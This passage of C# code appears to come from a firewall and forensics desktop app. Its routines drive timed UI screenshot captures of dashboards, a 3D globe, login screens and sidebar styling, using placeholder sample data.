                    win.SetLoggingShowcaseRows(sampleLogs, sLocal, eLocal, true);
                    win.InjectForensicHeatmapsShowcaseReport(sampleHeatmaps, true);
                    win.InjectExecutiveDashboardShowcaseData(showcase, sampleTransfers, sampleHeatmaps, BuildSampleV500ThreatVaultOverview(), true);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    win.SelectTab(13);
                    if (win.ExecutiveDashboardWorkspace != null && !win.ExecutiveDashboardWorkspace.IsWorldGlobeFullPage)
                    {
                        win.ExecutiveDashboardWorkspace.ToggleDashboardWorldGlobeFullPage();
                    }
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    // 1) Default All-Enabled State: 4K NASA ssc2006-02a-0 Milky Way Galactic Center + Capitals + Countries in Full Page
                    win.SaveRenderedPng(Path.Combine(outDir, "96-v668-nasa-4k-ssc2006-galaxy-default-on.png"));

                    // 2) Rotate Globe 165 deg East + 18 deg South -> verify 4K NASA panorama pans & tilts across opposite sky hemisphere!
                    if (win.ExecutiveDashboardWorkspace != null && win.ExecutiveDashboardWorkspace.WorldGlobeForVerify != null)
                    {
                        win.ExecutiveDashboardWorkspace.WorldGlobeForVerify.RotateByDegrees(165.0, -18.0);
                    }
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "97-v668-nasa-4k-galaxy-rotated-hemisphere.png"));

                    // 3) Toggle Capitals OFF and Countries OFF (leaving 4K NASA ssc2006-02a-0 Galaxy + 3D Orbital Traffic Sphere & Pins!)
                    if (win.ExecutiveDashboardWorkspace != null && win.ExecutiveDashboardWorkspace.WorldGlobeForVerify != null)
                    {
                        InteractiveWorldGlobeControl g = win.ExecutiveDashboardWorkspace.WorldGlobeForVerify;
                        g.ResetOrientation();
                        g.CapitalsToggleButtonForVerify.RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                        g.CountriesToggleButtonForVerify.RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                    }
                    win.UpdateLayout();
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "98-v668-nasa-4k-galaxy-capitals-countries-off.png"));

                    // 4) Return to Embedded Dashboard View with all 3 toggles back ON
                    if (win.ExecutiveDashboardWorkspace != null)
                    {
                        InteractiveWorldGlobeControl g = win.ExecutiveDashboardWorkspace.WorldGlobeForVerify;
                        if (g != null)
                        {
                            g.SetGlobeLayerState(true, true, true, true);
                        }
                        if (win.ExecutiveDashboardWorkspace.IsWorldGlobeFullPage)
                        {
                            win.ExecutiveDashboardWorkspace.ToggleDashboardWorldGlobeFullPage();
                        }
                    }
                    win.UpdateLayout();
                }
                else if (step == 5)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "99-v668-dashboard-embedded-nasa-4k-galaxy.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV6610VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            List<ConnectionRecord> sampleLogs = BuildNeutralSearchRows(showcase);
            DateTime eLocal = new DateTime(2026, 12, 19, 1, 30, 0, DateTimeKind.Local);
            DateTime sLocal = eLocal.AddHours(-12);
            ForensicTransferQueryReport sampleTransfers = BuildSampleForensicTransferReport();
            ForensicHeatmapReport sampleHeatmaps = ForensicHeatmapEngine.BuildFromRecords(
                sampleTransfers,
                showcase.ActiveConnections,
                showcase.RecentBlockedEvents,
                null,
                showcase.Policy,
                false);

            t.Interval = TimeSpan.FromMilliseconds(240);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    // 1) Default v6.6.10 Embedded Dashboard State: Galaxy OFF, Lon/Lat OFF, Capitals ON, Cities ON, Countries Borders ON (non-overlapping 5-toggle top bar)
                    win.EnsureFullScreenAfterLogin();
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.SetLoggingShowcaseRows(sampleLogs, sLocal, eLocal, true);
                    win.InjectForensicHeatmapsShowcaseReport(sampleHeatmaps, true);
                    win.InjectExecutiveDashboardShowcaseData(showcase, sampleTransfers, sampleHeatmaps, BuildSampleV500ThreatVaultOverview(), true);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    win.SelectTab(13);
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "102-v6610-default-galaxy-lonlat-off-clean-dashboard.png"));

                    // 2) Expand to Full Page, enable Lon/Lat ON, toggle Cities OFF & Countries Borders OFF (continents remain seamless!), and pin Right-Click Approximate GPS at Washington, DC (38.9072 N, 77.0369 W)!
                    if (win.ExecutiveDashboardWorkspace != null)
                    {
                        if (!win.ExecutiveDashboardWorkspace.IsWorldGlobeFullPage)
                        {
                            win.ExecutiveDashboardWorkspace.ToggleDashboardWorldGlobeFullPage();
                        }
                        InteractiveWorldGlobeControl g = win.ExecutiveDashboardWorkspace.WorldGlobeForVerify;
                        if (g != null)
                        {
                            g.FocusOnCoordinates(-42.0, 28.0, 1.35);
                            g.SetGlobeLayerState(false, true, true, false, false, true);
                            g.PinApproximateGpsMarker(38.9072, -77.0369, "Washington, DC · North America");
                        }
                    }
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "103-v6610-lonlat-on-countries-cities-off-continents-gps.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV6611VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            showcase.LicenseStatus = new LicenseStatusSnapshotDto
            {
                IsLicensed = true,
                TierLevel = 3,
                TierName = "ENTERPRISE",
                StatusCode = "ACTIVE"
            };
            showcase.LlmStatus = new LlmStatusSummaryInfo
            {
                ActivateLlm = true,
                OperatingMode = "Auto",
                SuspiciousActiveCount = 34
            };

            List<string> allPermIds = new List<string>();
            IList<PermissionDescriptor> allDescs = PermissionCatalog.GetAll();
            for (int pi = 0; pi < allDescs.Count; pi++) allPermIds.Add(allDescs[pi].PermissionId);
            ActiveAccountContextDto callerCtx = new ActiveAccountContextDto
            {
                IsAuthenticated = true,
                AccountId = "ACC-SUPER-01",
                Username = "owner.superadmin",
                DisplayName = "Owner Super Admin",
                Role = SubscriptionRoles.SuperAdmin,
                PlanTierLevel = 3,
                PlanDisplayName = "Tier 3 — Enterprise",
                SubscriptionId = "SUB-ENT-01",
                SubscriptionBillingState = "ACTIVE",
                CanOpenAdminConsole = true,
                MfaEnabled = true,
                AllowedPermissionIds = allPermIds
            };

            t.Interval = TimeSpan.FromMilliseconds(240);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    // 1) Settings -> Sidebar: Show renamed 'Custom Selected Button Font & Bar Colors' (Gold ONLY on selected Settings button; Admin & About keep theme colors!),
                    //    Section Divider Line controls (Cyan #22D3EE, Length 85%, Width 175px, Height 3.0px),
                    //    Section 2 (Policies..LLM) aligned to Middle of Section 2, and clean 'LLM' / 'Local Network' / 'Ignored' titles (no numbers)!
                    win.EnsureFullScreenAfterLogin();
                    win.ApplyActiveAccountContextToUi(callerCtx);
                    win.InjectVerificationSampleSnapshot(showcase);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;

                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        s.SidebarDockSide = "left";
                        s.LeftSidebarSections = UserDisplaySettings.BuildDefaultLeftSidebarSections();
                        s.SidebarDividerColorHex = "#22D3EE";
                        s.SidebarDividerLengthPct = 85.0;
                        s.SidebarDividerWidthPx = 175.0;
                        s.SidebarDividerHeightPx = 3.0;

                        // Section 2 (Middle: Policies..LLM) aligned to Middle
                        s.GetLeftSidebarSection(1).VerticalAlignmentMode = "middle";

                        // Section 3 (Bottom): Custom Selected Button Font & Bar Colors (Gold #F59E0B) -> ONLY selected 'Settings' turns Gold; 'Admin' & 'About' stay theme-colored!
                        LeftSidebarSectionStyleConfig s2 = s.GetLeftSidebarSection(2);
                        s2.UseCustomColors = true;
                        s2.CustomSelectedTextHex = "#F59E0B";
                        s2.CustomAccentBarHex = "#F59E0B";
                    });

                    win.SelectTab(10); // Settings
                    if (win.SettingsWorkspace != null)
                    {
                        win.SettingsWorkspace.SwitchSubPage(7); // Sidebar
                        if (win.SettingsWorkspace.LeftSidebarEditor != null)
                        {
                            win.SettingsWorkspace.LeftSidebarEditor.TargetSectionCheckBoxes[1].IsChecked = true;
                            win.SettingsWorkspace.LeftSidebarEditor.TargetSectionCheckBoxes[0].IsChecked = false;
                            win.SettingsWorkspace.LeftSidebarEditor.TargetSectionCheckBoxes[2].IsChecked = false;
                            win.SettingsWorkspace.LeftSidebarEditor.SyncFromSettings();
                        }
                    }
                    win.ApplyLeftSidebarSectionStyles();
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "104-v6611-sidebar-selected-only-dividers-sec2-middle.png"));

                    // 2) Move ONLY Section 2 (Middle: Policies..LLM) to Bottom of Section 2 (right above Divider 2) while Section 1 & Section 3 stay stationary!
                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        s.GetLeftSidebarSection(1).VerticalAlignmentMode = "bottom";
                    });
                    if (win.SettingsWorkspace != null && win.SettingsWorkspace.LeftSidebarEditor != null)
                    {
                        win.SettingsWorkspace.LeftSidebarEditor.SyncFromSettings();
                    }
                    win.ApplyLeftSidebarSectionStyles();
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "105-v6611-sidebar-sec2-bottom-aligned-clean-titles.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV663VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            win.InjectVerificationSampleSnapshot(showcase);

            t.Interval = TimeSpan.FromMilliseconds(240);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    // 1) Compact Auto-Sized 3D Glow Login Window: About Banner + "X" on Banner + Sign In Dropdown (Zero Top Banner, Zero Policy Disclosure)
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ConfigureShowcaseLoginAndRecoveryPreview();
                        win.MandatoryAuthOverlay.SelectAuthTab(0);
                        win.MandatoryAuthOverlay.Visibility = Visibility.Visible;
                    }
                    win.SyncCompactAuthWindowMode(true);
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "84-v663-login-about-banner-signin-3d-glow.png"));

                    // 2) Windows SSO Dropdown Tab ("Windows Login Password" & "Windows Hello Pin")
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.SelectAuthTab(3);
                    }
                    win.UpdateCompactAuthWindowAutoSizeAndBounds(false);
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "85-v663-login-windows-sso-tab-dropdown.png"));

                    // 3) Collapsed Drop-Down State (Clicking active tab collapses drawer & auto-shrinks window height snugly!)
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ToggleAuthTab(3);
                    }
                    win.UpdateCompactAuthWindowAutoSizeAndBounds(false);
                    win.UpdateLayout();
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "86-v663-login-collapsed-dropdown-autosized.png"));

                    // 4) License + fail-safe key tab + Triggered Failed-Login Timeout Notification
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ConfigureShowcaseEmergency120LetterLoaderPreview();
                        win.MandatoryAuthOverlay.ConfigureShowcaseTriggeredTimeoutNoticeForPreview(
                            "Invalid credentials. Account suspended for 15 minutes after 3 failed attempts (9 attempts remaining before permanent disablement).");
                    }
                    win.UpdateCompactAuthWindowAutoSizeAndBounds(false);
                    win.UpdateLayout();
                }
                else if (step == 5)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "87-v663-login-license-failsafe-and-timeout-alert.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV662VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            showcase.PublicIp = "198.51.100.42";
            showcase.PublicCity = "Denver";
            showcase.PublicRegion = "Colorado";
            showcase.PublicRegionCode = "CO";
            showcase.PublicCountryCode = "US";
            showcase.PublicCountryName = "United States";

            List<string> allPermIds = new List<string>();
            IList<PermissionDescriptor> allDescs = PermissionCatalog.GetAll();
            for (int pi = 0; pi < allDescs.Count; pi++) allPermIds.Add(allDescs[pi].PermissionId);
            ActiveAccountContextDto callerCtx = new ActiveAccountContextDto
            {
                IsAuthenticated = true,
                AccountId = "ACC-SUPER-01",
                Username = "owner.superadmin",
                DisplayName = "Owner Super Admin",
                Role = SubscriptionRoles.SuperAdmin,
                PlanTierLevel = 3,
                PlanDisplayName = "Tier 3 — Enterprise",
                SubscriptionId = "SUB-ENT-01",
                SubscriptionBillingState = "ACTIVE",
                CanOpenAdminConsole = true,
                MfaEnabled = true,
                AllowedPermissionIds = allPermIds
            };

            t.Interval = TimeSpan.FromMilliseconds(260);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    // 1) Clean Default State (Glow OFF, Box OFF, Shading OFF, Selected button stands out cleanly)
                    win.Width = 1560;
                    win.Height = 920;
                    win.ApplyActiveAccountContextToUi(callerCtx);
                    win.InjectVerificationSampleSnapshot(showcase);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    win.SelectTab(10); // Settings
                    if (win.SettingsWorkspace != null)
                    {
                        win.SettingsWorkspace.SwitchSubPage(7); // Left Sidebar Customizer
                    }
                    win.UpdateLayout();
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "81-v662-settings-left-sidebar-default-off.png"));

                    // 2) Customize all 3 sections differently to visually verify independent per-section control!
                    UserDisplaySettings.UpdateAndPersist(delegate(UserDisplaySettings s)
                    {
                        // Section 1 (Top): 14.5 px, Left aligned, Glow ON + Box ON (selected only), 5px spacing
                        LeftSidebarSectionStyleConfig s0 = s.GetLeftSidebarSection(0);
                        s0.FontSize = 14.5;
                        s0.ActiveFontBoostPx = 1.5;
                        s0.TextAlignmentMode = "left";
                        s0.ButtonSpacingPx = 5.0;
                        s0.EnableGlow = true;
                        s0.GlowSelectedOnly = false;
                        s0.GlowColorHex = "#22D3EE";
                        s0.GlowRadiusPx = 12.0;
                        s0.GlowOpacityPct = 75.0;
                        s0.EnableBox = true;
                        s0.BoxSelectedOnly = false;
                        s0.BoxColorHex = "#38BDF8";
                        s0.BoxThicknessPx = 1.5;

                        // Section 2 (Middle): 15.0 px, Center aligned, Section Shading ON + Button Shading ON, 7px spacing
                        LeftSidebarSectionStyleConfig s1 = s.GetLeftSidebarSection(1);
                        s1.FontSize = 15.0;
                        s1.TextAlignmentMode = "center";
                        s1.ButtonSpacingPx = 7.0;
                        s1.EnableSectionShading = true;
                        s1.SectionShadingHex = "#162A48";
                        s1.SectionShadingOpacityPct = 60.0;
                        s1.EnableButtonShading = true;
                        s1.ButtonShadingSelectedOnly = false;
                        s1.ButtonShadingHex = "#1E3A5F";
                        s1.ButtonShadingOpacityPct = 55.0;

                        // Section 3 (Bottom): 13.5 px, Right aligned, Custom Gold Active Standout + Box + Glow on selected Settings button!
                        LeftSidebarSectionStyleConfig s2 = s.GetLeftSidebarSection(2);
                        s2.FontSize = 13.5;
                        s2.ActiveFontBoostPx = 2.0;
                        s2.TextAlignmentMode = "right";
                        s2.ButtonSpacingPx = 3.0;
                        s2.UseCustomColors = true;
                        s2.CustomSelectedTextHex = "#F59E0B";
                        s2.CustomInactiveTextHex = "#CBD5E1";
                        s2.CustomAccentBarHex = "#F59E0B";
                        s2.EnableGlow = true;
                        s2.GlowSelectedOnly = true;
                        s2.GlowColorHex = "#F59E0B";
                        s2.GlowRadiusPx = 14.0;
                        s2.EnableBox = true;
                        s2.BoxSelectedOnly = true;
                        s2.BoxColorHex = "#F59E0B";
                        s2.EnableButtonShading = true;
                        s2.ButtonShadingSelectedOnly = true;
                        s2.ButtonShadingHex = "#451A03";
                        s2.ButtonShadingOpacityPct = 65.0;
                    });
                    if (win.SettingsWorkspace != null && win.SettingsWorkspace.LeftSidebarEditor != null)
                    {
                        win.SettingsWorkspace.LeftSidebarEditor.TargetSectionCheckBoxes[0].IsChecked = false;
                        win.SettingsWorkspace.LeftSidebarEditor.TargetSectionCheckBoxes[2].IsChecked = true;
                        win.SettingsWorkspace.LeftSidebarEditor.SyncFromSettings();
                    }
                    win.ApplyLeftSidebarSectionStyles();
                    win.UpdateLayout();
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "82-v662-left-sidebar-3sections-independent-styles.png"));

                    // 3) Clone Section 2 -> Apply to All 3 Sections & verify compact 1280x840 layout
                    if (win.SettingsWorkspace != null && win.SettingsWorkspace.LeftSidebarEditor != null)
                    {
                        win.SettingsWorkspace.LeftSidebarEditor.CloneSourceComboBox.SelectedIndex = 1;
                        win.SettingsWorkspace.LeftSidebarEditor.ApplyToAllButton.RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                    }
                    win.Width = 1280;
                    win.Height = 840;
                    win.ApplyLeftSidebarSectionStyles();
                    win.UpdateLayout();
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "83-v662-left-sidebar-cloned-apply-all-1280.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV654VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            List<ConnectionRecord> sampleLogs = BuildNeutralSearchRows(showcase);
            DateTime eLocal = new DateTime(2026, 12, 18, 1, 30, 0, DateTimeKind.Local);
            DateTime sLocal = eLocal.AddHours(-12);
            ForensicTransferQueryReport sampleTransfers = BuildSampleForensicTransferReport();
            ForensicHeatmapReport sampleHeatmaps = ForensicHeatmapEngine.BuildFromRecords(
                sampleTransfers,
                showcase.ActiveConnections,
                showcase.RecentBlockedEvents,
                null,
                showcase.Policy,
                false);

            t.Interval = TimeSpan.FromMilliseconds(260);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.SetLoggingShowcaseRows(sampleLogs, sLocal, eLocal, true);
                    win.InjectForensicHeatmapsShowcaseReport(sampleHeatmaps, true);
                    win.InjectExecutiveDashboardShowcaseData(showcase, sampleTransfers, sampleHeatmaps, BuildSampleV500ThreatVaultOverview(), true);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;

                    // 1) AFTER All-Browsers Compound Subtree Tiered Flow Map (direct comparison vs 94a-before-all-browsers-tiered-layout.png)
                    win.SelectTab(5);
                    if (win.ForensicsSubTabButtons != null && win.ForensicsSubTabButtons.Length > 0 && win.ForensicsSubTabButtons[0] != null)
                    {
                        win.ForensicsSubTabButtons[0].RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                    }
                    if (win.ForensicsWorkspace != null)
                    {
                        if (win.ForensicsWorkspace.IsRightDockVisible) win.ForensicsWorkspace.ToggleRightDock();
                        win.ForensicsWorkspace.ApplyReport(BuildSampleAllBrowsersForensicReport());
                    }
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "94b-after-all-browsers-tiered-subtree-layout.png"));

                    // 2) AFTER Dense 10-Endpoint Multi-Subcolumn Fan-Out + Upper Registry Side-Artifact (direct comparison vs 95a-before-dense-fanout-tiered-layout.png)
                    ProcessForensicReport denseRep = new ProcessForensicReport
                    {
                        ProcessId = 4120,
                        ParentProcessId = 1440,
                        ParentProcessDisplay = "explorer.exe (PID 1440)",
                        ProcessName = "msedge.exe",
                        ProcessStatus = "Running",
                        ExecutablePath = @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
                        ExecutableExists = true,
                        SignatureSummary = "Signed · Microsoft Corporation SHA-256 Verified"
                    };
                    denseRep.GraphNodes.Add(new ForensicGraphNode { Id = "p_exp", Kind = "Ancestor", Tier = 0, Pid = 1440, Callout = "SOURCE / PARENT PROCESS (PPID)", Title = "explorer.exe (PID 1440)", Subtitle = "Signed · Microsoft Windows Shell", DetailLine1 = @"Exe: C:\Windows\explorer.exe" });
                    denseRep.GraphNodes.Add(new ForensicGraphNode { Id = "t_edge", Kind = "Target", Tier = 1, Pid = 4120, Callout = "INVESTIGATED PROCESS", Title = "msedge.exe (PID 4120 · Running)", Subtitle = "Signed · Microsoft Corporation SHA-256 Verified", DetailLine1 = @"Exe: C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" });
                    denseRep.GraphNodes.Add(new ForensicGraphNode { Id = "reg_edge", Kind = "Registry", Tier = 2, Callout = "REGISTRY ENTRY", Title = "Registry: Edge Security Policy", Subtitle = @"HKLM\SOFTWARE\Policies\Microsoft\Edge", DetailLine1 = "Val: DnsOverHttpsMode = secure" });

                    string[][] destSpecs = new string[][]
                    {
                        new string[] { "api.alpha-cloud.example:443", "US", "United States", "NetAllowed", "ALLOWED · US Cloud API" },
                        new string[] { "cdn.alpha-cloud.example:443", "US", "United States", "NetAllowed", "ALLOWED · US Cloud CDN" },
                        new string[] { "auth.alpha-cloud.example:443", "US", "United States", "NetAllowed", "ALLOWED · US OAuth Gateway" },
                        new string[] { "edge.eu-relay.example:443", "DE", "Germany", "NetAllowed", "LOGGED · DE Non-FVEY Relay" },
                        new string[] { "metrics.eu-relay.example:443", "DE", "Germany", "NetAllowed", "LOGGED · DE Non-FVEY Telemetry" },
                        new string[] { "portal.seoul-cloud.example.kr:443", "KR", "South Korea", "NetAllowed", "LOGGED · KR Cloud Portal" },
                        new string[] { "c2.hostile-node.example:8443", "RU", "Russia", "NetBlocked", "BLOCKED · Sovereign Policy (RU)" },
                        new string[] { "drop.hostile-node.example:8443", "RU", "Russia", "NetBlocked", "BLOCKED · Sovereign Policy (RU)" }
                    };
                    denseRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "p_exp", ToId = "t_edge", Label = "SpawnedProcess", IsSpine = true });
                    denseRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "t_edge", ToId = "reg_edge", Label = "RegistryAccessed", IsDashed = true });
                    for (int di = 0; di < destSpecs.Length; di++)
                    {
                        string nid = "dn_" + di;
                        bool isBlk = destSpecs[di][3] == "NetBlocked";
                        denseRep.GraphNodes.Add(new ForensicGraphNode
                        {
                            Id = nid,
                            Kind = destSpecs[di][3],
                            Tier = 5,
                            Callout = isBlk ? "BLOCKED DESTINATION" : "NETWORK CONNECTION",
                            Title = "Endpoint: " + destSpecs[di][0],
                            Subtitle = destSpecs[di][4],
                            TargetDomain = destSpecs[di][0].Split(':')[0],
                            CountryCode = destSpecs[di][1],
                            CountryName = destSpecs[di][2]
                        });
                        denseRep.GraphEdges.Add(new ForensicGraphEdge
                        {
                            FromId = "t_edge",
                            ToId = nid,
                            Label = isBlk ? "BlockedCallout" : "NetworkConnection",
                            IsBlocked = isBlk,
                            IsDashed = isBlk
                        });
                    }
                    win.ForensicsWorkspace.ApplyReport(denseRep);
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "95b-after-dense-fanout-tiered-subtree-layout.png"));

                    // 3) SSH + Registry + 3 Destinations Reference Topology (Screenshot 2 visual reference verification)
                    win.ForensicsWorkspace.ApplyReport(BuildSampleSshRegistryFlowReport());
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "99-v654-ssh-reference-tiered-subtree-layout.png"));

                    // 4) 3D World Globe with States/Provinces, Cities, and National Capitals (★) on World Heatmap Full-Page & Zoomed!
                    win.SelectTab(5);
                    if (win.ForensicsSubTabButtons != null && win.ForensicsSubTabButtons.Length > 3 && win.ForensicsSubTabButtons[3] != null)
                    {
                        win.ForensicsSubTabButtons[3].RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                    }
                    if (win.ForensicHeatmapsWorkspace != null && win.ForensicHeatmapsWorkspace.WorldGlobeForVerify != null)
                    {
                        InteractiveWorldGlobeControl hmGlobe = win.ForensicHeatmapsWorkspace.WorldGlobeForVerify;
                        if (!win.ForensicHeatmapsWorkspace.IsWorldHeatmapFullPage && hmGlobe.OnToggleFullPageRequested != null)
                        {
                            hmGlobe.OnToggleFullPageRequested();
                        }
                        hmGlobe.FocusOnCoordinates(-94.0, 38.5, 2.25);
                        hmGlobe.SelectCountryForInspection("US", false);
                    }
                }
                else if (step == 5)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "96-v654-world-globe-states-cities-capitals-us.png"));

                    // 5) Dashboard 3D Globe showing East Asia / Europe States, Cities & Capitals (★ Seoul, ★ Tokyo, ★ Beijing)
                    if (win.ForensicHeatmapsWorkspace != null && win.ForensicHeatmapsWorkspace.IsWorldHeatmapFullPage &&
                        win.ForensicHeatmapsWorkspace.WorldGlobeForVerify != null &&
                        win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.OnToggleFullPageRequested != null)
                    {
                        win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.OnToggleFullPageRequested();
                    }
                    win.SelectTab(13);
                    if (win.ExecutiveDashboardWorkspace != null && win.ExecutiveDashboardWorkspace.WorldGlobeForVerify != null)
                    {
                        InteractiveWorldGlobeControl dashGlobe = win.ExecutiveDashboardWorkspace.WorldGlobeForVerify;
                        dashGlobe.FocusOnCoordinates(128.0, 36.5, 2.35);
                        dashGlobe.SelectCountryForInspection("KR", false);
                    }
                }
                else if (step == 6)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "97-v654-dashboard-globe-states-cities-capitals-kr.png"));

                    // 6) Minimized HUD Banner while Locked displaying live Firewall + Live / LAN / Blocked / Logged counters!
                    win.MinimizeToAlwaysOnTopBanner();
                }
                else if (step == 7)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "98-v654-minimized-banner-live-data.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV655VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            List<ConnectionRecord> sampleLogs = BuildNeutralSearchRows(showcase);
            DateTime eLocal = new DateTime(2026, 12, 18, 9, 30, 0, DateTimeKind.Local);
            DateTime sLocal = eLocal.AddHours(-12);
            ForensicTransferQueryReport sampleTransfers = BuildSampleForensicTransferReport();
            ForensicHeatmapReport sampleHeatmaps = ForensicHeatmapEngine.BuildFromRecords(
                sampleTransfers,
                showcase.ActiveConnections,
                showcase.RecentBlockedEvents,
                null,
                showcase.Policy,
                false);

            t.Interval = TimeSpan.FromMilliseconds(260);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.SetLoggingShowcaseRows(sampleLogs, sLocal, eLocal, true);
                    win.InjectForensicHeatmapsShowcaseReport(sampleHeatmaps, true);
                    win.InjectExecutiveDashboardShowcaseData(showcase, sampleTransfers, sampleHeatmaps, BuildSampleV500ThreatVaultOverview(), true);
                    if (win.MandatoryAuthOverlay != null) win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;

                    // 1) 3D World Globe Full-Page Map showing Traffic Pins with City/State + Enlarged Connection Forensic Popup
                    win.SelectTab(5);
                    if (win.ForensicsSubTabButtons != null && win.ForensicsSubTabButtons.Length > 3 && win.ForensicsSubTabButtons[3] != null)
                    {
                        win.ForensicsSubTabButtons[3].RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                    }
                    if (win.ForensicHeatmapsWorkspace != null && win.ForensicHeatmapsWorkspace.WorldGlobeForVerify != null)
                    {
                        InteractiveWorldGlobeControl hmGlobe = win.ForensicHeatmapsWorkspace.WorldGlobeForVerify;
                        if (!win.ForensicHeatmapsWorkspace.IsWorldHeatmapFullPage && hmGlobe.OnToggleFullPageRequested != null)
                        {
                            hmGlobe.OnToggleFullPageRequested();
                        }
                        hmGlobe.FocusOnCoordinates(-96.0, 39.5, 2.25);
                        IList<GlobeConnectionPoint> conns = hmGlobe.ConnectionsForVerify;
                        GlobeConnectionPoint pick = null;
                        for (int ci = 0; ci < conns.Count; ci++)
                        {
                            if (conns[ci] != null && (!string.IsNullOrEmpty(conns[ci].Domain) || !string.IsNullOrEmpty(conns[ci].City)))
